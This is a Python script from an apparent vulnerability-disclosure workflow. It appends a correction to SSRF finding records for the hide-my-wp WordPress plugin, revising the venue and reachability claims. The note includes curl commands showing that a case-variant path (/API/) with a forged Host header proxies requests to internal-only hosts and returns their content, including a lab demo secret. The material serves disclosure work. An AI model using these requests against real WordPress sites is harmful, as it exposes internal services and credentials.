"""Two corrections to the hide-my-wp 7.0.08 SSRF record (2026-07-30, user challenged both claims).

1. REACHABILITY (strengthened, and the first PoC path was partly luck).
   The original PoC used the renamed path in its exact case (/api/...). That only reaches the
   mapper while WordPress's rewrite rules for the renamed REST path are NOT in effect - e.g. right
   after an admin sets the option and before flushing permalinks. Once flushed, /api/... is served
   by the REST server itself and template_redirect never fires, so the proxy is skipped.
   The DURABLE path is a CASE VARIANT: HMWP_Models_Files::buildRedirect() compiles its reverse
   mapping with the case-insensitive flag ('#^/' . <renamed> . '(.*)#i'), while WordPress's own
   rewrite rule is case-sensitive. So /API/... 404s in WordPress, then the plugin's mapper matches
   it anyway and proxies. Measured with rewrites fully flushed.

2. VENUE (corrected - I was wrong).
   Wordfence lists "Server-Side Request Forgery" under Explicitly Out of Scope Vulnerabilities
   (re-read live 2026-07-30). My earlier note said Wordfence accepts SSRF because the submission
   form has an SSRF dropdown value; a dropdown value is not a scope statement.
"""
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
sys.stdout.reconfigure(encoding="utf-8", errors="replace")

from rt import kb  # noqa: E402

NOTE = (
    "CORRECTION 2026-07-30 (reachability strengthened + venue fixed).\n"
    "REACHABILITY: the durable exploit path is a CASE VARIANT of the renamed REST path, not its "
    "exact case. Files::buildRedirect() compiles the reverse mapping as '#^/<renamed>(.*)#i' "
    "(case-insensitive) while WordPress's rewrite rule for that path is case-sensitive. Measured "
    "from the host with rewrites fully flushed (WP 7.0.1 + hide-my-wp 7.0.08, mode=lite, "
    "wp-json path 'api'):\n"
    "  curl -H 'Host: internal-secret' http://localhost:8080/api/    -> 200, the SITE's own REST "
    "index (1.3 MB) - the REST server answered, the proxy was skipped\n"
    "  curl -H 'Host: internal-secret' http://localhost:8080/API/    -> 200, 100 bytes: "
    "{\"internal_api\":\"admin-only\",\"db_password\":\"RT-LAB-DEMO-SECRET-9f21\",...} - the "
    "INTERNAL-ONLY document, verbatim\n"
    "  curl -H 'Host: internal-secret' http://localhost:8080/API/x   -> 200, the internal nginx "
    "404 page (nginx/1.31.3, while the site is Apache/2.4.68)\n"
    "  curl http://localhost:8080/API/  (no Host header)              -> the site's own response, "
    "so the Host header is what redirects the fetch\n"
    "  Control: the attacking host cannot even resolve 'internal-secret'.\n"
    "This REMOVES the 'before the permalink flush' caveat: the vulnerability is reachable in a "
    "normal steady-state install, which is stronger than the original write-up claimed.\n"
    "The response is returned to the caller verbatim - this is a READ SSRF, not blind.\n"
    "VENUE: Wordfence is NOT a valid venue. 'Server-Side Request Forgery' is on their Explicitly "
    "Out of Scope list (wordfence.com/threat-intel/bug-bounty-program/#scope, re-read live "
    "2026-07-30). Their submission form having an SSRF dropdown value is not a scope statement - "
    "that was my error. WPScan is the venue; Patchstack only via the read-SSRF exception (§H-7b)."
)

for fid in ("c05c55e6d24c59be", "fe9a559a00947e31"):
    rec = kb._read_record(kb.FINDINGS_DIR, fid)
    if rec is None:
        print("NOT FOUND", fid)
        continue
    dyn = dict(rec.get("dynamic") or {})
    dyn["evidence"] = (dyn.get("evidence", "") + "\n\n" + NOTE).strip()
    dyn["method"] = "engine3-dynamic + escalation/chain pass + 2026-07-30 correction"
    rec["dynamic"] = dyn
    rec.setdefault("verification", []).append({
        "method": "engine3-dynamic re-verification (case-variant path)",
        "result": "confirmed",
        "detail": NOTE,
    })
    rec.setdefault("history", []).append({
        "at": kb._now(), "engine": "engine3-dynamic",
        "verdict": "confirmed", "evidence": NOTE,
    })
    kb._write_record(kb.FINDINGS_DIR, fid, rec)
    print("updated", fid)
